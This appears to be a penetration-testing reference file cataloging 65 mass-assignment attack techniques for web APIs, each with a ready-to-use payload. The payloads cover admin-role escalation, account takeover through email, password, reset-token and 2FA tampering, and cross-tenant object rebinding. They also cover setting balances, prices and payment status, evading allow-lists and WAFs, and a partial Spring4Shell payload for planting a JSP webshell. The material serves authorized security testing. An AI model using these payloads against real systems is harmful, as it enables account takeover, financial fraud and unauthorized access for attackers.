# Mass Assignment Technique Catalog (50+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload and when to use it. Grouped §A–§H. Foundation is the OWASP API3:2023 /
Mass Assignment Cheat Sheet; advanced entries draw on HackTricks,
PayloadsAllTheThings, framework docs, and real CVE/bounty writeups. Replace sensitive
writes with read-back-confirmed PoCs on your own test objects in client work. Legend:
`‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 10 · §B 8 · §C 7 · §D 9 · §E 6 · §F 9 · §G 9 · §H 7 =
> **65** distinct techniques. Pick by discovery stage (`02`), field intent (`05`),
> and framework (`04`).

---

## §A — Discovery & confirmation primitives

**▸ A1. GET→POST key diff ★.** Subtract the fields you submit from the fields the
`GET` returns; the remainder are candidate write keys (`02`).
```
GET /api/users/me → includes "role","verified","credit"; form sends only "name"
```

**▸ A2. Benign-unknown-key probe ★.** Add one harmless unknown key; if it's accepted
(no 400, request succeeds, round-trips) autobinding is live and permissive.
```json
{"name":"Bob","zqxj_probe":"1"}
```

**▸ A3. Swagger/OpenAPI schema pull.** Read request schemas for the full property set,
including `readOnly` fields the binder still accepts.
```
GET /v2/api-docs   GET /openapi.json   GET /swagger.json
```

**▸ A4. GraphQL input-type introspection.** Mutation input objects enumerate bindable
fields.
```graphql
{__type(name:"UpdateUserInput"){inputFields{name type{name}}}}
```

**▸ A5. Type-confusion error oracle.** Send a wrong type to force an error that names
columns/valid fields.
```json
{"role":{}}   {"verified":"notabool"}   → "unknown attribute", stack trace, enum list
```

**▸ A6. Unpermitted-parameter log/response signal.** Rails logs `Unpermitted
parameters: :role`; DRF returns field maps — confirms both the field name and that an
allow-list exists.
```json
{"name":"Bob","role":"admin"}   → watch for "Unpermitted parameters" / 200-but-ignored
```

**▸ A7. Read-back confirmation ★.** After the write, `GET` the object and prove the
value changed — a 200 ≠ a bind.
```
PUT {"role":"admin"}  → 200   then  GET /me → "role":"admin"  (bound) vs "user" (ignored)
```

**▸ A8. Behavioral diff (silent bind).** Field isn't returned; detect via unlocked
behavior — a once-403 admin route now 200s after binding `role=admin`.

**▸ A9. Second-order read.** The bound value surfaces elsewhere (admin list, export,
email) — confirm there when the write endpoint hides it.
```
PUT {"is_staff":true}  then  GET /admin/users  (your row shows is_staff=true)
```

**▸ A10. Content-type fork probe.** Re-send the same object as JSON *and* as
form-encoded; binders often take different paths and accept different keys.
```
Content-Type: application/json   vs   application/x-www-form-urlencoded   vs   application/xml
```

---

## §B — Privilege / role escalation fields

Set at **registration** (bind before any admin can review) or **profile update**.

**▸ B1. `isAdmin`/`is_admin` boolean flip ★.** The textbook case; add to any
profile/signup write.
```json
{"email":"me@test","password":"x","isAdmin":true}
```

**▸ B2. `role`/`roles` string set ★.** Elevate the role directly.
```json
{"name":"Bob","role":"admin"}        {"name":"Bob","role":"superadmin"}
```

**▸ B3. `role_id`/`group_id` foreign-key set.** When roles are a table; set the FK to
the privileged row (often `1`).
```json
{"role_id":1}        {"group_id":1,"usergroup":"administrators"}
```

**▸ B4. Django `is_staff`/`is_superuser` ★.** Django's admin gate fields; binds via a
`ModelForm` with `fields='__all__'` or a permissive serializer.
```json
{"username":"bob","is_staff":true,"is_superuser":true}
```

**▸ B5. `permissions`/`scopes` array injection.** Grant capabilities directly where
authz is a list.
```json
{"permissions":["*"]}   {"scopes":["admin","users:write"]}   {"perms":["ALL"]}
```

**▸ B6. `accountType`/`tier`/`plan`/`level` upgrade.** Promote to a paid/privileged
tier (billing + feature bypass).
```json
{"accountType":"enterprise"}   {"plan":"pro","tier":"gold","access_level":9}
```

**▸ B7. Nested role via related object.** Bind a privileged nested/associated record
(Rails `accepts_nested_attributes_for`, Laravel relations).
```json
{"user":{"role":"admin"},"profile_attributes":{"admin":true}}
```

**▸ B8. Signup-time privilege bind ★.** The create path is often less guarded than
update — set privilege at account creation before any moderation.
```json
POST /register {"email":"a@test","password":"x","role":"admin","verified":true}
```

---

## §C — Trust / state flag flips

Flip a boolean/enum that gates a workflow or trust decision (`../business-logic`).

**▸ C1. `verified`/`email_confirmed` flip ★.** Skip email/phone verification; unlock
gated features or sender reputation.
```json
{"email_confirmed":true,"verified":true,"phone_verified":true}
```

**▸ C2. `approved`/`is_approved` flip ★.** Self-approve a record pending review (KYC,
listing, withdrawal, vendor application).
```json
{"status":"approved","is_approved":true,"kyc_verified":true}
```

**▸ C3. `active`/`enabled` flip.** Reactivate a disabled/banned account, or enable a
feature flag.
```json
{"is_active":true,"enabled":true,"banned":false,"locked":false}
```

**▸ C4. `status`/`state`/`stage` enum jump ★.** Advance a state machine past a gate
(order `paid`/`shipped`, ticket `closed`, doc `published`).
```json
{"status":"paid"}   {"state":"completed"}   {"stage":"published"}
```

**▸ C5. `visibility`/`published`/`featured` toggle.** Make private content public, or
feature your own content.
```json
{"visibility":"public","published":true,"featured":true}
```

**▸ C6. `is_deleted`/`deleted`/`deleted_at` tamper.** Undelete (resurrect a removed
record) or soft-delete someone else's via other bugs.
```json
{"is_deleted":false,"deleted_at":null}
```

**▸ C7. `created_at`/`updated_at`/`version` tamper.** Backdate records (fraud, SLA,
coupon windows) or break optimistic-locking by forcing a `version`.
```json
{"created_at":"2000-01-01T00:00:00Z","version":1}
```

---

## §D — Ownership / identity rebinding (object & account takeover)

IDOR-adjacent: rebind the key that says *who owns this*. Cross-check `../idor`,
`../access-control`.

**▸ D1. `user_id`/`owner_id` rebind on create ★.** Create an object owned by a
victim, or reassign yours to them / theirs to you.
```json
POST /api/notes {"title":"x","owner_id":‹victim-id›}
```

**▸ D2. `user_id` rebind on update = object takeover ★.** Change an object's owner to
yourself to seize it (or Homakov's GitHub case: add your key to another account by
rebinding the key's `user_id`).
```json
PUT /api/keys/‹id› {"user_id":‹your-id›}        # the 2012 Rails/GitHub pattern
```
See [GitHub public-key mass-assignment incident (Homakov, 2012)](https://github.blog/2012-03-04-public-key-security-vulnerability-and-mitigation/).

**▸ D3. `account_id`/`org_id`/`tenant_id` rebind ★.** Move an object into another
tenant/org, or pull a victim's object into yours — cross-tenant takeover.
```json
{"tenant_id":‹victim-tenant›}   {"org_id":‹target-org›}
```

**▸ D4. `email` rebind → ATO ★.** Change the account email to yours without the usual
verification step, then reset the password.
```json
PUT /account {"email":"attacker@evil.test"}
```

**▸ D5. `email_confirmed`+`email` combo ATO.** Set the new email *and* mark it
confirmed in one write to skip the verify loop.
```json
{"email":"attacker@evil.test","email_confirmed":true}
```

**▸ D6. `password`/`password_hash` direct set ★.** Some models expose the credential
field to the binder.
```json
{"password":"newpass123"}   {"password_hash":"‹precomputed-bcrypt›"}
```

**▸ D7. Reset-token / `password_reset_token` set.** Plant a known reset token, then
"use" it.
```json
{"reset_password_token":"attacker-known","reset_sent_at":"2099-01-01"}
```

**▸ D8. 2FA/OAuth binding tamper.** Disable or rebind a second factor / linked SSO
identity (`../oauth-saml`).
```json
{"otp_required_for_login":false,"two_factor_enabled":false,"provider_uid":"‹yours›"}
```

**▸ D9. `id`/primary-key set on create.** Force a chosen PK to collide with/overwrite
a target row, or to predict the created object's id.
```json
POST /api/items {"id":‹victim-item-id›,"name":"x"}
```

---

## §E — Financial / value tampering

**▸ E1. `balance`/`credit`/`wallet`/`points` set ★.** Give yourself money/credit.
```json
{"balance":1000000}   {"credit":9999}   {"loyalty_points":100000}
```

**▸ E2. `price`/`amount`/`cost` override on an order/cart item ★.** Buy at your price
(`../business-logic`).
```json
POST /cart {"product_id":42,"price":0.01,"quantity":1}
```

**▸ E3. `discount`/`discount_percent`/`coupon` injection.** Apply an unearned
discount via a bindable field rather than a coupon code.
```json
{"discount_percent":100}   {"discount":500,"is_free":true}
```

**▸ E4. `total`/`subtotal`/`currency` override.** Set the order total directly, or
swap to a weaker currency.
```json
{"total":0,"subtotal":0,"currency":"‹low-value›"}
```

**▸ E5. `is_paid`/`paid`/`payment_status` flip ★.** Mark an order paid without
payment (combine with §C4 state jump).
```json
{"is_paid":true,"payment_status":"captured","status":"paid"}
```

**▸ E6. `quota`/`limit`/`rate_limit` raise.** Lift your own usage/rate/storage caps.
```json
{"api_quota":1000000,"storage_limit":999999,"rate_limit":0}
```

---

## §F — Wire-shape & encoding variants

Same key, a shape the binder accepts when flat fails (`06` has the full matrix).

**▸ F1. Nested object ★.** For bean/relation binders (Rails `user[...]`, Laravel,
Spring beans, Mongoose subdocs).
```json
{"user":{"role":"admin"}}          form: user[role]=admin
```

**▸ F2. Dotted path ★.** Spring `DataBinder` and Struts OGNL bind dotted nested
properties.
```
address.city=x&user.role=admin
```

**▸ F3. Array / multi-value.** When the field is a collection (roles, permissions).
```json
{"roles":["admin"]}        form: role[]=admin   roles[0]=admin
```

**▸ F4. Rails nested-attributes shape.** `accepts_nested_attributes_for` opens
`*_attributes` keys.
```json
{"user":{"roles_attributes":[{"name":"admin"}]}}
```

**▸ F5. Boolean/truthy coercion.** Binder's bool parse differs from validators — try
every truthy form.
```json
{"verified":true}  {"verified":1}  {"verified":"true"}  {"verified":"on"}  {"verified":"1"}
```

**▸ F6. Query+body merge (param smuggling) ★.** Append the key as a query string on a
POST; stacks that merge `query`+`body` bind it.
```
POST /api/users/me?role=admin   body:{"name":"Bob"}
```

**▸ F7. HTTP Parameter Pollution.** Duplicate the key so validator and binder disagree
on which value wins.
```
role=user&role=admin        {"role":"user","role":"admin"}   (last-wins binders)
```

**▸ F8. XML / alternate serializer body.** Switch `Content-Type` to one whose
deserializer binds fields the JSON/form path filters.
```xml
<user><role>admin</role><verified>true</verified></user>
```

**▸ F9. Case / separator variation of the key.** Match the object's real convention
when your first guess is ignored.
```json
{"isAdmin":true} {"is_admin":true} {"admin":true} {"IsAdmin":true} {"user_role":"admin"}
```

---

## §G — Framework-specific binding & allow/deny-list bypass

Full mechanics in `04`.

**▸ G1. Rails strong-params nested gap ★.** Top-level permit is strict but a permitted
nested hash passes arbitrary keys (`permit(user: {})` or `permit!`).
```json
{"user":{"profile":{"role":"admin"}}}        # if profile hash is permitted wholesale
```

**▸ G2. Rails pre-4 / `attr_accessible` legacy.** Old apps with no strong params bind
everything; the original 2012 class.
```json
{"user":{"admin":true,"user_id":1}}
```

**▸ G3. Spring missing `@InitBinder` ★.** No `setAllowedFields` → every bean setter
binds; set privileged properties directly.
```
isAdmin=true&role=ADMIN
```

**▸ G4. Spring4Shell `class.module.classLoader` RCE ★.** Deny-list hole in
`DataBinder` lets you reach the class loader → write a JSP webshell (CVE-2022-22965).
```
class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&...
```
See [Rapid7 Spring4Shell analysis](https://www.rapid7.com/blog/post/ra-cve-2022-22965-analysis/)
and the `../el-ognl-injection` skill. ⚑ Needs Spring < 5.3.18/5.2.20 on JDK 9+, WAR on Tomcat.

**▸ G5. Django `fields='__all__'` ★.** `ModelForm`/serializer with `__all__` binds
every column including `is_staff`.
```json
{"username":"bob","is_superuser":true}
```

**▸ G6. Laravel `$guarded=[]` / `Model::unguard()` ★.** Empty deny-list (or a global
unguard left in prod) removes all protection — bind anything.
```json
{"name":"Bob","is_admin":true,"email_verified_at":"2020-01-01"}
```
See [Laravel mass-assignment deep dive](https://larasec.substack.com/p/in-depth-mass-assignment-vulnerabilities).

**▸ G7. Laravel request-merge gap.** `Model::create($request->all())` with only
`$fillable` set — any fillable field is bindable; combine with a fillable field that
*looks* harmless but gates logic.
```json
{"settings":{"role":"admin"}}   # fillable JSON column holding authz
```

**▸ G8. ASP.NET over-posting ★.** No `[Bind(Include=...)]`/view model → post extra
fields onto the model; `TryUpdateModel`/`UpdateModel` bind them.
```
Name=Bob&IsAdmin=true&Balance=99999
```

**▸ G9. Node ORM whole-body bind ★.** `Model.create(req.body)` /
`instance.update(req.body)` with no `fields:[...]` (Sequelize) or unguarded Mongoose
`findOneAndUpdate(filter, req.body)` binds every matching column.
```json
{"username":"bob","isAdmin":true,"role":"admin"}
```

---

## §H — Validation / WAF / filter bypass & advanced

**▸ H1. Allow-list field-name near-miss.** If `role` is stripped, try synonyms the
code may also read (`user_role`, `roleName`, `authorities`, `grantedRole`).
```json
{"authorities":["ROLE_ADMIN"]}   {"roleName":"admin"}
```

**▸ H2. Nested to dodge a flat allow-list ★.** A deny/allow-list keyed on top-level
names misses the same field nested (`F1`/`G1`).
```json
{"user":{"role":"admin"}}   when flat {"role":...} is filtered
```

**▸ H3. Second-order / stored mass assignment.** Bind the field on a create step that
is *re-read* and persisted later without re-filtering (profile → background job).
```json
POST /draft {"role":"admin"}   then  POST /draft/‹id›/publish   (copies all fields)
```

**▸ H4. Mixed-content-type bypass.** Validation middleware parses JSON but the binder
also accepts form/XML on the same route — send the body in the unvalidated format
(`F8`).

**▸ H5. Case/whitespace/unicode key mangling.** WAF rules keyed on exact `"role"` miss
`"Role"`, `" role"`, `"role"` where the parser still normalizes to `role`.
```json
{"Role":"admin"}   {" role":"admin"}   {"role":"admin"}
```

**▸ H6. Array-wrap to bypass scalar validators.** A validator expecting a scalar skips
an array, which the binder still reduces to a value.
```json
{"role":["admin"]}   {"verified":[true]}
```

**▸ H7. Type-juggling privilege bind.** Send `role` as an object/number where a loose
binder coerces it past a string-only allow-list check.
```json
{"role":{"toString":"admin"}}   {"is_admin":1}   {"is_admin":"yes"}
```

---

## Choosing fast

- Don't know the fields? → §A discovery, then `02`.
- Know the field intent? → §B privilege · §C flags · §D ownership/ATO · §E money.
- Flat key ignored? → §F wire-shapes and §H2 nesting.
- Hit an allow-list / it's a specific stack? → §G and `04`.
- Validation/WAF in the way? → §H.
- Spring + old version? → §G4 Spring4Shell → `../el-ognl-injection`.
- Confirmed a write? → escalate impact in `05`.
